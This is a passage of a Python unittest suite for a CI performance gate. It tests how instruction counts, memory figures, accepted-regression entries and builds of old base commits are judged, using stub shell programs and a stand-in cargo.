    def test_a_tree_git_cannot_read_is_no_base_without_a_checker(self):
        # The base's `tools` tree, or its program's directory, gone from the
        # objects: `git cat-file -e HEAD^1:<path>` exits 128 there, as it
        # does for a path the base has not, and the first versions of this
        # step took that for "the base has none" -- this tree's checker, or
        # an empty program choosing this tree's for the I/O. `git ls-tree`
        # lists the tree or fails; and a file it lists that git cannot read
        # fails the step too.
        program = "const IO_WORKLOADS: &[(&str, usize)] = &[];\n"
        for gone in ("tools", os.path.dirname(gate.PROGRAM), gate.PROGRAM):
            self.dir.cleanup()
            os.makedirs(self.repo)
            self.commit({"README.md": "x\n", gate.CHECKER: STUB_CHECKER.format(who="BASE"), gate.PROGRAM: program})
            self.commit({gate.CHECKER: STUB_CHECKER.format(who="HEAD"), gate.PROGRAM: program + "// head\n"})
            obj = self.sh("rev-parse", f"HEAD^1:{gone}")
            os.unlink(os.path.join(self.repo, ".git", "objects", obj[:2], obj[2:]))
            for job in self.FIRST:
                with self.subTest(job, unreadable=gone):
                    said = self.assertRefused(job, "::error")
                    self.assertIn(os.path.basename(gone), said)


class Tracing(unittest.TestCase):
    """Where strace cannot count, `io` and `io-measure` count nothing: exit
    0 on a developer's machine, a failure under CI."""

    def test_no_strace_fails_under_ci_alone(self):
        with mock.patch.object(gate.shutil, "which", return_value=None), \
                contextlib.redirect_stderr(io.StringIO()) as err:
            with mock.patch.dict(os.environ, {"GITHUB_ACTIONS": "true"}):
                self.assertEqual(gate.main(["io-measure", "--head-server", "s", "--client", "c", "--out", "o.json"]), 1)
            with mock.patch.dict(os.environ, {"GITHUB_ACTIONS": ""}):
                self.assertEqual(gate.main(["io-measure", "--head-server", "s", "--client", "c", "--out", "o.json"]), 0)
        self.assertIn("nothing measured", err.getvalue())
        self.assertIn("Nothing measured", err.getvalue())


class Names(unittest.TestCase):
    """This tree's workloads held to the base's own program's: none dropped,
    none the base had and did not run passed on."""

    NAMES = {"a": 1_000, "b": 1_000, "gone": 20}

    def test_the_bases_workloads_are_read_off_its_table(self):
        self.assertEqual(gate.workload_names(GATE_RS), self.NAMES)

    def test_a_base_without_the_program_has_none(self):
        self.assertEqual(gate.workload_names(""), {})

    def test_a_table_not_read_whole_is_refused(self):
        for bad in (
            "fn main() {}",
            GATE_RS.replace('("b", 1_000, core_b),', '("b", ROWS, core_b),'),
        ):
            with self.subTest(bad=bad[:40]), self.assertRaises(ValueError):
                gate.workload_names(bad)

    def test_a_dropped_workload_fails_by_name(self):
        rows, failed = gate.judge(results(), [], base_names=self.NAMES)
        self.assertTrue(failed)
        v = {r[0]: r[5] for r in rows}
        self.assertTrue(v["gone"].startswith("FAILED: dropped"), v)
        self.assertEqual(v["a"], "ok")

    def test_a_workload_the_base_had_and_did_not_run_fails(self):
        res = results()
        res["workloads"]["a"]["base"] = []
        res["workloads"]["a"]["base_error"] = "a: exit 101\nthread 'main' panicked"
        rows, failed = gate.judge(res, [], base_names={"a": 1_000, "b": 1_000})
        self.assertTrue(failed)
        self.assertIn("did not run it", {r[0]: r[5] for r in rows}["a"])

    def test_a_new_workload_the_base_cannot_run_is_held_to_nothing(self):
        res = results(c=0.5)
        res["workloads"]["c"]["base"] = []
        res["workloads"]["c"]["base_error"] = "c: no statement `frobnicate`"
        rows, failed = gate.judge(res, [], base_names={"a": 1_000, "b": 1_000})
        self.assertFalse(failed)
        self.assertTrue({r[0]: r[5] for r in rows}["c"].startswith("new"))

    def test_without_the_bases_names_a_base_that_failed_fails(self):
        res = results()
        res["workloads"]["a"]["base"] = []
        res["workloads"]["a"]["base_error"] = "a: exit 101"
        _, failed = gate.judge(res, [])
        self.assertTrue(failed)

    def test_a_workload_this_tree_did_not_run_fails(self):
        res = results()
        res["workloads"]["a"]["head"] = []
        _, failed = gate.judge(res, [])
        self.assertTrue(failed)


# A program's memory fixtures, as the base's gate.rs lists them.
MEMORY_RS = GATE_RS + """
const MEMORY_INDEXES: &[(&str, usize, MemorySetup, MemoryBuild)] = &[
    ("x", 100_000, rows_x, index_x),
    ("y", 100_000, rows_y, index_y),
    ("gone", 1_000, rows_gone, index_gone),
];
"""

MEMORY_BASE = 1_000_000


def memory_results(**moves):
    """Memory results of fixtures `x` and `y` and those named, MEMORY_RUNS
    runs a side, each figure MEMORY_BASE bytes in the base's; a fixture
    named moved in this tree's by its delta, a fraction -- both figures, or
    the one a (metric, delta) pair names."""
    out = {"metric": "memory", "runs": gate.MEMORY_RUNS, "indexes": {}}
    for name in sorted({"x", "y", *moves}):
        move = moves.get(name, 0.0)
        metric, d = move if isinstance(move, tuple) else (None, move)
        base = {"rows": 100_000, "memory_bytes": MEMORY_BASE, "live": MEMORY_BASE}
        head = {k: round(v * (1 + d)) if k != "rows" and metric in (None, k) else v for k, v in base.items()}
        out["indexes"][name] = {
            "rows": 100_000,
            "base": [dict(base) for _ in range(gate.MEMORY_RUNS)],
            "head": [dict(head) for _ in range(gate.MEMORY_RUNS)],
        }
    return out


def memory_entry(workload="x", metric="memory_bytes", most="+5.5%", reason=REASON):
    return {"workload": workload, "metric": metric, "most": most, "reason": reason}


def memory_verdicts(res, entries=(), base_names=None):
    rows, failed = gate.judge_memory(res, list(entries), base_names=base_names)
    return {r[0]: r[5] for r in rows}, failed


class Memory(unittest.TestCase):
    """What each index holds in memory, held to the base's at +2%: an index
    grown 5% fails naming it and the figure, one within 2% passes, an entry
    the pull request adds naming the index and the figure lets it through
    and one naming another does not; every run of a side the same to the
    byte, or no figure."""

    def test_an_index_grown_five_percent_fails_naming_it_and_the_figure(self):
        # Fails under `deltas[k] < threshold` read as `> threshold * 2.5`,
        # or the figure left out of MEMORY_METRICS.
        for metric in gate.MEMORY_METRICS:
            with self.subTest(metric):
                v, failed = memory_verdicts(memory_results(x=(metric, 0.05)))
                self.assertTrue(failed)
                self.assertEqual(v["x"], f"FAILED: {metric} +2% or more")
                self.assertEqual(v["y"], "ok")
        v, _ = memory_verdicts(memory_results(x=0.05))
        self.assertEqual(v["x"], "FAILED: memory_bytes +2% or more; live +2% or more")

    def test_within_two_percent_passes(self):
        # Fails under a bar of 1%, the instructions'.
        v, failed = memory_verdicts(memory_results(x=0.019))
        self.assertFalse(failed)
        self.assertEqual(v["x"], "ok")
        # The bar itself fails, as the instructions' does.
        self.assertTrue(memory_verdicts(memory_results(x=0.02))[1])

    def test_a_shrink_passes(self):
        v, failed = memory_verdicts(memory_results(x=-0.30))
        self.assertFalse(failed)
        self.assertEqual(v["x"], "ok")

    def test_an_entry_naming_it_excuses_it(self):
        v, failed = memory_verdicts(memory_results(x=("memory_bytes", 0.05)), [memory_entry()])
        self.assertFalse(failed, v)
        self.assertEqual(v["x"], "accepted (PERF_ACCEPTED): memory_bytes up to +5.5%")

    def test_an_entry_naming_another_does_not(self):
        # Fails where an entry is matched by its workload alone, or by its
        # metric alone.
        grown = memory_results(x=("memory_bytes", 0.05))
        for other in (memory_entry(workload="y"), memory_entry(metric="live")):
            with self.subTest(other):
                v, failed = memory_verdicts(grown, [other])
                self.assertTrue(failed)
                self.assertEqual(v["x"], "FAILED: memory_bytes +2% or more")
        # Nor does an entry of the instructions' or the bytes an op.
        for metric in gate.INSTRUCTION_METRICS:
            with self.subTest(metric):
                e = dict(memory_entry(), metric=metric)
                self.assertTrue(memory_verdicts(grown, [e])[1])

    def test_an_entry_lets_no_more_than_its_most(self):
        v, failed = memory_verdicts(memory_results(x=("live", 0.06)), [memory_entry(metric="live")])
        self.assertTrue(failed)
        self.assertEqual(v["x"], "FAILED: live past its PERF_ACCEPTED entry's +5.5%")

    def test_an_entry_naming_no_fixture_is_refused(self):
        with self.assertRaises(ValueError):
            memory_verdicts(memory_results(), [memory_entry(workload="z")])

    def test_runs_that_differ_fail_naming_every_runs_value(self):
        # A size no run repeats is no figure: one run moved by a byte fails
        # the side, whichever it is, where a median would take the others.
        for side in ("head", "base"):
            with self.subTest(side):
                res = memory_results()
                res["indexes"]["x"][side][1]["live"] += 1
                v, failed = memory_verdicts(res)
                self.assertTrue(failed)
                who = "this tree's" if side == "head" else "the base's"
                self.assertEqual(v["x"], f"FAILED: {who} runs differ, a size no run repeats: "
                                         f"live 1,000,000, 1,000,001, 1,000,000")

    def test_fewer_runs_fail(self):
        res = memory_results()
        res["indexes"]["x"]["base"].pop()
        v, failed = memory_verdicts(res)
        self.assertTrue(failed)
        self.assertEqual(v["x"], f"FAILED: fewer than {gate.MEMORY_RUNS} runs a side")

    def test_sides_that_read_other_rows_fail(self):
        res = memory_results()
        for r in res["indexes"]["x"]["base"]:
            r["rows"] = 50_000
        v, failed = memory_verdicts(res)
        self.assertTrue(failed)
        self.assertIn("the two sides read other data", v["x"])

    def test_the_bases_fixtures_dropped_or_unrun_fail_and_a_new_one_is_held_to_nothing(self):
        names = gate.memory_names(MEMORY_RS)
        self.assertEqual(names, {"x": 100_000, "y": 100_000, "gone": 1_000})
        res = memory_results(new=0.5)
        res["indexes"]["new"]["base"] = []
        res["indexes"]["new"]["base_error"] = "new: query error: no index kind `@frob`"
        res["indexes"]["y"]["base"] = []
        res["indexes"]["y"]["base_error"] = "y: exit 101"
        v, failed = memory_verdicts(res, base_names=names)
        self.assertTrue(failed)
        self.assertTrue(v["gone"].startswith("FAILED: dropped"), v)
        self.assertEqual(v["y"], "FAILED: the base's build did not run it")
        self.assertEqual(v["new"], "new: held to nothing")
        self.assertEqual(v["x"], "ok")

    def test_a_base_whose_program_lists_none_holds_none(self):
        # A release's tag from before the figures: its growth since then was
        # no pull request's, shown and never judged -- where the base's names
        # are not known at all, judged.
        res = memory_results(x=0.05)
        v, failed = memory_verdicts(res, base_names={})
        self.assertFalse(failed)
        self.assertEqual(v["x"], "shown: the base's program lists no memory fixtures")
        self.assertTrue(memory_verdicts(res)[1])

    def test_a_fixture_this_tree_did_not_run_fails_saying_why(self):
        res = memory_results()
        res["indexes"]["x"]["head"] = []
        res["indexes"]["x"]["head_error"] = "x: exit 101\nthread 'main' panicked: no index kind"
        v, failed = memory_verdicts(res)
        self.assertTrue(failed)
        self.assertEqual(v["x"], "FAILED: this tree's build did not run it: thread 'main' panicked: no index kind")

    def test_a_base_from_before_the_figures_lists_none(self):
        self.assertEqual(gate.memory_names(GATE_RS), {})
        self.assertEqual(gate.memory_names(""), {})
        for bad in (MEMORY_RS.replace('("y", 100_000, rows_y, index_y),', '("y", ROWS, rows_y, index_y),'),
                    MEMORY_RS.replace('("y", 100_000, rows_y, index_y),', '("y", 100_000),')):
            with self.subTest(bad=bad[-120:]), self.assertRaises(ValueError):
                gate.memory_names(bad)

    def test_the_form_of_a_memory_entry(self):
        gate.checked([memory_entry(), memory_entry(metric="live", most="+2%")])
        for bad in (memory_entry(most="+1.9%"), dict(memory_entry(), file="x"), dict(memory_entry(), call="fsync"),
                    memory_entry(most="+1")):
            with self.subTest(bad), self.assertRaises(ValueError):
                gate.checked([bad])

    def test_the_table_shows_both_figures_a_row_and_the_moves(self):
        res = memory_results(x=("live", 0.05))
        rows, _ = gate.judge_memory(res)
        text = gate.memory_table(res, rows)
        self.assertIn("| x | 100,000 | 1,000,000 → 1,000,000 | +0.00% | 10.0 | 1,000,000 → 1,050,000 | +5.00% | 10.5 "
                      "| FAILED: live +2% or more |", text)

    def test_results_of_another_metric_are_refused(self):
        with self.assertRaises(ValueError):
            gate.judge_memory(results())
        with self.assertRaises(ValueError):
            gate.judge(memory_results())


class MemoryCheck(unittest.TestCase):
    """The check judges the memory figures `run` counts beside the
    instructions, and a file of them alone; the holdout's options refuse
    them; an entry the base holds lets nothing through."""

    setUp = Reading.setUp
    write = Reading.write
    run_check = Reading.run_check

    def test_beside_the_instructions_either_fails_the_check(self):
        res = results()
        res["memory"] = memory_results(x=0.05)
        code, summary = self.run_check(res, [], [])
        self.assertEqual(code, 1)
        self.assertIn("### Instructions and heap bytes an op", summary)
        self.assertIn("### What each index holds in memory", summary)
        self.assertIn("| x | 100,000 |", summary)
        res["memory"] = memory_results(x=0.019)
        self.assertEqual(self.run_check(res, [], [])[0], 0)
        res = results(a=0.02)
        res["memory"] = memory_results()
        self.assertEqual(self.run_check(res, [], [])[0], 1)

    def test_an_entry_the_pull_request_adds_lets_it_through_one_the_base_holds_does_not(self):
        res = results()
        res["memory"] = memory_results(x=("memory_bytes", 0.05))
        code, summary = self.run_check(res, [memory_entry()], [])
        self.assertEqual(code, 0, summary)
        self.assertIn("accepted (PERF_ACCEPTED): memory_bytes up to +5.5%", summary)
        self.assertEqual(self.run_check(res, [memory_entry()], [memory_entry()])[0], 1)

    def test_a_file_of_them_alone_is_judged_by_its_metric(self):
        program = self.write("gate.rs", MEMORY_RS)
        code, summary = self.run_check(memory_results(), [], [], ["--base-program", program])
        self.assertEqual(code, 1)
        self.assertIn("| gone | 1,000 | - | - | - | - | - | - | FAILED: dropped", summary)
        code, summary = self.run_check(memory_results(x=0.05), [], [],
                                       ["--base-program", self.write("old.rs", GATE_RS)])
        self.assertEqual(code, 0, summary)
        self.assertIn("shown: the base's program lists no memory fixtures", summary)

    def test_results_without_the_figures_the_base_lists_fail(self):
        # `run` reads them unless told not to: a count that lost them would
        # pass every index unjudged.
        program = self.write("gate.rs", MEMORY_RS)
        code, summary = self.run_check(results(gone=0.0), [], [], ["--base-program", program])
        self.assertEqual(code, 1, summary)
        self.assertIn("lists 3 memory fixtures (gone, x, y) and these results hold none", summary)
        # A base from before the figures lists none, and the holdout's
        # replays, judged with --expect, read none.
        old = self.write("old.rs", GATE_RS)
        self.assertEqual(self.run_check(results(gone=0.0), [], [], ["--base-program", old])[0], 0)
        code, summary = self.run_check(results(gone=0.0), [], [], ["--base-program", program, "--expect", "pass"])
        self.assertEqual(code, 0, summary)
        res = results(gone=0.0)
        res["memory"] = memory_results(gone=0.0)
        self.assertEqual(self.run_check(res, [], [], ["--base-program", program])[0], 0)

    def test_the_holdouts_options_refuse_them(self):
        res = results()
        res["memory"] = memory_results()
        for more in (["--expect", "pass"], ["--cannot-run", "a=the base's own error words"]):
            for judged in (res, memory_results()):
                with self.subTest(more=more, metric=judged["metric"]):
                    code, summary = self.run_check(judged, [], [], more)
                    self.assertEqual(code, 1)
                    self.assertIn("refused its input", summary)
                    self.assertIn("--no-memory", summary)


# A program each side of a memory test runs: `--list-memory` and `memory
# NAME` as gate.rs answers them, or, without them, as a program from
# before the figures does (exit 2).
FAKE_PROGRAM = """#!/bin/sh
case "$1" in
  --list-memory) {listing} ;;
  memory) echo "memory: $2 rows={rows} memory_bytes={held} live=$(( {live} + ${{EXTRA:-0}} ))" ;;
  *) echo "usage: gate --list | gate WORKLOAD" >&2; exit 2 ;;
esac
"""


class MemoryRuns(unittest.TestCase):
    """A fixture's run read off the program's line, natively: what a
    program before the figures says, and a run of other rows refused."""

    setUp = Reading.setUp

    def program(self, name, listing='echo "x 100000"; echo "y 100000"', rows=100_000, held=500, live=600):
        path = os.path.join(self.dir.name, name)
        with open(path, "w", encoding="utf-8") as f:
            f.write(FAKE_PROGRAM.format(listing=listing, rows=rows, held=held, live=live))
        os.chmod(path, 0o755)
        return path

    def test_each_run_is_its_line(self):
        b, h = self.program("base"), self.program("head", live=700)
        res = gate.measure_memory(b, h, 3, 2, log=lambda m: None)
        self.assertEqual(res["indexes"]["x"]["base"], [{"rows": 100_000, "memory_bytes": 500, "live": 600}] * 3)
        self.assertEqual(res["indexes"]["x"]["head"], [{"rows": 100_000, "memory_bytes": 500, "live": 700}] * 3)
        v, failed = memory_verdicts(res)
        self.assertTrue(failed)
        self.assertEqual(v["x"], "FAILED: live +2% or more")

    def test_a_base_from_before_the_figures_is_held_to_nothing(self):
        old = self.program("old", listing="exit 2")
        res = gate.measure_memory(old, self.program("head"), 3, 2, log=lambda m: None)
        self.assertEqual(res["indexes"]["x"]["base"], [])
        self.assertIn("lists no memory fixtures", res["indexes"]["x"]["base_error"])
        v, failed = memory_verdicts(res, base_names=gate.memory_names(GATE_RS))
        self.assertFalse(failed)
        self.assertEqual(v["x"], "new: held to nothing")
        with self.assertRaises(RuntimeError):
            gate.measure_memory(None, old, 3, 2, log=lambda m: None)

    def test_a_run_of_other_rows_is_refused(self):
        res = gate.measure_memory(None, self.program("head", rows=5), 3, 2, log=lambda m: None)
        self.assertEqual(res["indexes"]["x"]["head"], [])
        self.assertIn("did not read its 100000 rows", res["indexes"]["x"]["head_error"])
        self.assertTrue(memory_verdicts(res)[1])

    def test_a_base_listing_other_rows_is_not_held_to_them(self):
        b = self.program("base", listing='echo "x 50000"; echo "y 100000"')
        res = gate.measure_memory(b, self.program("head"), 3, 2, log=lambda m: None)
        self.assertEqual(res["indexes"]["x"]["base"], [])
        self.assertIn("50000 rows in the base's program", res["indexes"]["x"]["base_error"])
        self.assertEqual(len(res["indexes"]["y"]["base"]), 3)


class MemoryBuilds(unittest.TestCase):
    """The counted program pays nothing for the memory figures: `run` reads
    them off a build of their own, compiled with MEMORY_ENV, and counts the
    instructions of the other, compiled without it whatever the environment
    holds, which it leaves in the target directory for `io`; and it reads
    them unless told not to."""

    setUp = Reading.setUp

    def cargo(self):
        """A cargo that "builds" the program as a file saying what
        MEMORY_ENV held."""
        path = os.path.join(self.dir.name, "cargo")
        with open(path, "w", encoding="utf-8") as f:
            f.write(textwrap.dedent(f"""\
                #!/bin/sh
                out="$CARGO_TARGET_DIR/release/examples"
                mkdir -p "$out"
                echo "memory=${{{gate.MEMORY_ENV}:-}}" > "$out/gate"
                """))
        os.chmod(path, 0o755)
        return path

    def test_the_memory_build_is_its_own_and_the_counted_one_never_is(self):
        cargo, target = self.cargo(), os.path.join(self.dir.name, "target")
        quiet = lambda m: None
        with mock.patch.dict(os.environ, {gate.MEMORY_ENV: "1"}):
            counted, read = gate.build_side(self.dir.name, None, target, cargo, quiet, True)
            # The counted build made last: the target directory's `gate`,
            # which `io` builds again and finds built, is the counted one.
            for path, said in ((read, "memory=1"), (counted, "memory=")):
                with open(path, encoding="utf-8") as f:
                    self.assertEqual(f.read().strip(), said, path)
            alone = gate.build(self.dir.name, None, target, cargo, quiet)
        self.assertEqual((os.path.basename(counted), os.path.basename(read)), ("gate", "gate-memory"))
        self.assertEqual(alone, counted)
        with open(counted, encoding="utf-8") as f:
            self.assertEqual(f.read().strip(), "memory=")
        self.assertEqual(gate.build_side(self.dir.name, None, target, cargo, quiet, False), (counted, None))

    def run_gate(self, *more, head_read=True):
        """`run` with its builds and counts stood in for: its exit, the
        results it wrote, and the binaries each count was handed."""
        handed = {}

        def worktree(ref, where):
            os.makedirs(os.path.join(where, os.path.dirname(gate.PROGRAM)), exist_ok=True)
            return "b" * 40

        def build_side(tree, target, target_dir, cargo, log, memory):
            read = os.path.join(target_dir, "gate-memory") if memory else None
            if "head" in target_dir and not head_read:
                read = None
            return os.path.join(target_dir, "gate"), read

        def measure_bins(base_bin, head_bin, *a, **k):
            handed["instructions"] = (base_bin, head_bin)
            return results()

        def measure_memory(base_bin, head_bin, *a, **k):
            handed["memory"] = (base_bin, head_bin)
            return memory_results()

        work, out = os.path.join(self.dir.name, "work"), os.path.join(self.dir.name, "results.json")
        stand_ins = dict(counting=lambda: True, worktree=worktree, build_side=build_side,
                         measure_bins=measure_bins, measure_memory=measure_memory)
        with mock.patch.multiple(gate, **stand_ins), contextlib.redirect_stdout(io.StringIO()):
            code = gate.main(["run", "--base", "HEAD", "--work", work, "--out", out, "--no-check", "--keep", *more])
        got = None
        if os.path.exists(out):
            with open(out, encoding="utf-8") as f:
                got = json.load(f)
        return code, got, handed, work

    def test_run_reads_each_index_off_the_memory_builds_unless_told_not_to(self):
        code, res, handed, work = self.run_gate()
        self.assertEqual(code, 0)
        self.assertEqual(res["memory"], memory_results())
        side = lambda s, name: os.path.join(work, f"{s}-target", name)
        self.assertEqual(handed["instructions"], (side("base", "gate"), side("head", "gate")))
        self.assertEqual(handed["memory"], (side("base", "gate-memory"), side("head", "gate-memory")))
        code, res, handed, _ = self.run_gate("--no-memory")
        self.assertEqual(code, 0)
        self.assertNotIn("memory", res)
        self.assertNotIn("memory", handed)

    def test_a_head_whose_memory_build_fails_counts_nothing(self):
        code, res, handed, _ = self.run_gate(head_read=False)
        self.assertEqual(code, 1)
        self.assertIsNone(res)
        self.assertEqual(handed, {})

    def test_a_base_whose_memory_build_failed_says_so_of_each(self):
        listing = 'echo "x 100000"'
        path = os.path.join(self.dir.name, "head")
        with open(path, "w", encoding="utf-8") as f:
            f.write(FAKE_PROGRAM.format(listing=listing, rows=100_000, held=500, live=600))
        os.chmod(path, 0o755)
        res = gate.measure_memory(None, path, 3, 2, log=lambda m: None, base_built=False)
        self.assertEqual(res["indexes"]["x"]["base"], [])
        self.assertIn("the base's memory build did not build", res["indexes"]["x"]["base_error"])
        v, failed = memory_verdicts(res, base_names={"x": 100_000})
        self.assertTrue(failed)
        self.assertEqual(v["x"], "FAILED: the base's build did not run it")


class OldBase(unittest.TestCase):
    """A base with no program of its own that builds this tree's only
    without the workloads whose loops need what it lacks -- v0.2.0 against
    `repl-land` and `repl-send` -- is counted with this tree's program
    built without them (OLD_BASE_CFG) on both sides, by `cargo rustc` for
    the example alone, those named as not at the base and held to nothing;
    so is a replayed pair from before the program, the holdout's, whose
    head does not build it whole either. A base with a program of its own
    falls back to it and never to that, a base building the program whole
    -- a pull request's -- builds nothing more, a head that is this tree,
    has its own copy or stands beside such a base stops where it does not
    build whole, and a base that builds neither counts nothing and says
    why."""

    setUp = Reading.setUp
    write = Reading.write
    run_check = Reading.run_check

    # This tree's list, read as `run` reads it: the source's, cfg'd
    # entries and all.
    with open(os.path.join(gate.ROOT, gate.PROGRAM), encoding="utf-8") as f:
        WHOLE = gate.workload_names(f.read())
    LACKED = ("repl-land", "repl-send")

    def run_gate(self, base_builds, head_builds=("whole", "old"), own=False, replay=False, head_own=False):
        """`run` against a base whose program builds as `base_builds` says
        -- `whole` (this tree's), `own` (its own copy, where `own` gives it
        one) and `old` (this tree's under OLD_BASE_CFG) -- and a head, this
        tree or a replayed commit (`replay`, with a copy of its own where
        `head_own` gives it one), as `head_builds` does: its exit, its
        results, the binaries each count was handed, the builds it asked
        for and its log."""
        builds, handed, state = [], {}, {"own": False}

        def worktree(ref, where):
            # Made anew, as `worktree` makes it: no copy a run before left.
            shutil.rmtree(where, ignore_errors=True)
            os.makedirs(os.path.join(where, os.path.dirname(gate.PROGRAM)))
            if own if os.path.basename(where) == "base" else head_own:
                with open(os.path.join(where, gate.PROGRAM), "w", encoding="utf-8") as f:
                    f.write(GATE_RS)
            return "b" * 40

        def git(*args, cwd=None):
            # The one git call `run` makes once its trees are made: the
            # base's own program checked out over this tree's copy.
            self.assertEqual(args, ("checkout", "--", gate.PROGRAM))
            state["own"] = True
            return ""

        def build_side(tree, target, target_dir, cargo, log, memory, old_base=False):
            side = "head" if target_dir.endswith("head-target") else "base"
            kind = "old" if old_base else "own" if side == "base" and state["own"] else "whole"
            builds.append((side, kind))
            if kind not in (head_builds if side == "head" else base_builds):
                log(f"the {side}'s {kind} program did not build")
                return None, None
            path = os.path.join(target_dir, f"gate-{kind}")
            return path, path + "-memory" if memory else None

        def listed(binary):
            # Only the program built without them is listed: the whole
            # program's list is the source's, and the cfg'd build writes
            # over the whole binary's path (`build`).
            self.assertTrue(binary.endswith("gate-old"), binary)
            return [(n, ops) for n, ops in self.WHOLE.items() if n not in self.LACKED]

        def measure_bins(base_bin, head_bin, *a, **k):
            handed["instructions"] = (base_bin, head_bin)
            return results()

        def measure_memory(base_bin, head_bin, *a, **k):
            handed["memory"] = (base_bin, head_bin)
            return memory_results()

        work, out = os.path.join(self.dir.name, "work"), os.path.join(self.dir.name, "results.json")
        if os.path.exists(out):
            os.unlink(out)
        stand_ins = dict(counting=lambda: True, worktree=worktree, git=git, build_side=build_side, listed=listed,
                         measure_bins=measure_bins, measure_memory=measure_memory)
        said = io.StringIO()
        with mock.patch.multiple(gate, **stand_ins), contextlib.redirect_stdout(said):
            code = gate.main(["run", "--base", "HEAD", *(["--head", "HEAD"] if replay else []), "--work", work,
                              "--out", out, "--no-check", "--keep"])
        got = None
        if os.path.exists(out):
            with open(out, encoding="utf-8") as f:
                got = json.load(f)
        return code, got, handed, sorted(builds), said.getvalue()

    def binaries(self, kind):
        side = lambda s, name: os.path.join(self.dir.name, "work", f"{s}-target", name)
        return ((side("base", f"gate-{kind}"), side("head", f"gate-{kind}")),
                (side("base", f"gate-{kind}-memory"), side("head", f"gate-{kind}-memory")))

    def test_a_base_from_before_the_program_is_held_without_what_it_lacks(self):
        code, res, handed, builds, said = self.run_gate(base_builds=("old",))
        self.assertEqual(code, 0, said)
        self.assertEqual(res["not_at_base"], {"repl-land": 1_000, "repl-send": 1_000})
        self.assertEqual(res["programs"], "this tree's")
        # Both sides built without them, and both counted so: the head's
        # whole program is never held to the base's reduced one.
        self.assertEqual(builds, [("base", "old"), ("base", "whole"), ("head", "old"), ("head", "whole")])
        counted, read = self.binaries("old")
        self.assertEqual(handed, {"instructions": counted, "memory": read})
        self.assertIn("not at the base, held to nothing: repl-land, repl-send", said)

    def test_a_base_with_a_program_of_its_own_falls_back_to_it_and_never_to_less(self):
        code, res, handed, builds, _ = self.run_gate(base_builds=("own", "old"), own=True)
        self.assertEqual(code, 0)
        self.assertEqual(res["programs"], "each tree's own")
        self.assertNotIn("not_at_base", res)
        self.assertEqual(builds, [("base", "own"), ("base", "whole"), ("head", "whole")])
        self.assertEqual(handed["instructions"][0], self.binaries("own")[0][0])
        # Its own failing too, the base holds the head to nothing: no
        # workload of a program the base has is left out this way.
        code, res, handed, builds, said = self.run_gate(base_builds=("old",), own=True)
        self.assertEqual((code, res, handed), (1, None, {}))
        self.assertEqual(builds, [("base", "own"), ("base", "whole"), ("head", "whole")])
        self.assertIn("neither with this tree's nor its own: nothing to hold the head to", said)

    def test_a_base_building_the_program_whole_builds_nothing_more(self):
        code, res, handed, builds, _ = self.run_gate(base_builds=("whole", "old"))
        self.assertEqual(code, 0)
        self.assertNotIn("not_at_base", res)
        self.assertEqual(builds, [("base", "whole"), ("head", "whole")])
        counted, read = self.binaries("whole")
        self.assertEqual(handed, {"instructions": counted, "memory": read})

    def test_a_base_that_builds_neither_counts_nothing_and_says_why(self):
        code, res, handed, builds, said = self.run_gate(base_builds=())
        self.assertEqual((code, res, handed), (1, None, {}))
        self.assertEqual(builds, [("base", "old"), ("base", "whole"), ("head", "old"), ("head", "whole")])
        self.assertIn(
            "the base builds no gate program, neither with this tree's whole nor without the workloads an old "
            f"base lacks (--cfg {gate.OLD_BASE_CFG}), and has none of its own: nothing to hold the head to", said)

    def test_a_head_that_does_not_build_without_them_counts_nothing(self):
        code, res, handed, _, said = self.run_gate(base_builds=("old",), head_builds=("whole",))
        self.assertEqual((code, res, handed), (1, None, {}))
        self.assertIn("an item only a left-out workload uses lacks the cfg", said)

    def test_a_replayed_pair_from_before_the_program_is_held_without_what_both_lack(self):
        # perf-holdout.yml's pairs: neither commit builds this tree's
        # program whole since #852, and both build it without them.
        code, res, handed, builds, said = self.run_gate(base_builds=("old",), head_builds=("old",), replay=True)
        self.assertEqual(code, 0, said)
        self.assertEqual(res["not_at_base"], {"repl-land": 1_000, "repl-send": 1_000})
        self.assertEqual(builds, [("base", "old"), ("base", "whole"), ("head", "old"), ("head", "whole")])
        counted, read = self.binaries("old")
        self.assertEqual(handed, {"instructions": counted, "memory": read})
        # One that builds it neither way lacks more than they need.
        code, res, handed, _, said = self.run_gate(base_builds=("old",), head_builds=(), replay=True)
        self.assertEqual((code, res, handed), (1, None, {}))
        self.assertIn("a replayed head that builds it neither whole nor so lacks more than they need", said)

    def test_a_head_that_does_not_build_whole_stops_but_beside_a_base_as_old(self):
        stopped = "the gate program does not build at the head"
        # This tree; a replayed head with a program of its own; a replayed
        # head beside a base that builds the program whole, or has its own:
        # none is built without them, whatever it would build so.
        for case in (dict(base_builds=("old",)), dict(base_builds=("old",), replay=True, head_own=True),
                     dict(base_builds=("whole", "old"), replay=True),
                     dict(base_builds=("own", "old"), own=True, replay=True)):
            code, res, handed, builds, said = self.run_gate(head_builds=("old",), **case)
            self.assertEqual((code, res, handed), (1, None, {}), case)
            self.assertEqual(builds, [("base", "whole"), ("head", "whole")], case)
            self.assertIn(stopped, said, case)

    def test_the_check_holds_what_is_not_at_the_base_to_nothing_and_names_it(self):
        # perf-release.yml holds a tag without a program to this tree's list.
        listing = GATE_RS.replace('("gone", 20, core_gone),', '("repl-land", 1_000, repl_land),')
        program = self.write("this_gate.rs", listing)
        res = results()
        code, summary = self.run_check(res, [], [], ["--base-program", program])
        self.assertEqual(code, 1)
        self.assertIn("| repl-land | 1000 | - | - | - | - | - | - | - | - | FAILED: dropped", summary)
        res["not_at_base"] = {"repl-land": 1_000}
        code, summary = self.run_check(res, [], [], ["--base-program", program])
        self.assertEqual(code, 0, summary)
        self.assertIn(f"| repl-land | 1000 | - | - | - | - | - | - | - | - | {gate.NOT_AT_BASE} |", summary)
        self.assertIn("**Not at the base: `repl-land`.** The base has no program of its own", summary)
        self.assertIn(f"built without it (`--cfg {gate.OLD_BASE_CFG}`)", summary)
        # A holdout pair's expectation, held to this tree's list too.
        code, summary = self.run_check(res, [], [], ["--base-program", program, "--expect", "pass"])
        self.assertEqual(code, 0, summary)
        # `run`'s own check reads the tag's empty program, and an entry
        # added since the tag naming the workload is no unknown name.
        empty = self.write("tag_gate.rs", "")
        code, summary = self.run_check(res, [entry(workload="repl-land")], [], ["--base-program", empty])
        self.assertEqual(code, 0, summary)
        res["workloads"]["repl-land"] = res["workloads"]["a"]
        code, summary = self.run_check(res, [], [], ["--base-program", program])
        self.assertEqual(code, 1)
        self.assertIn("refused its input", summary)
        self.assertIn("repl-land: named as not at the base and counted on both sides", summary)

    def cargo(self):
        """A cargo that "builds" the program as a file of its arguments and
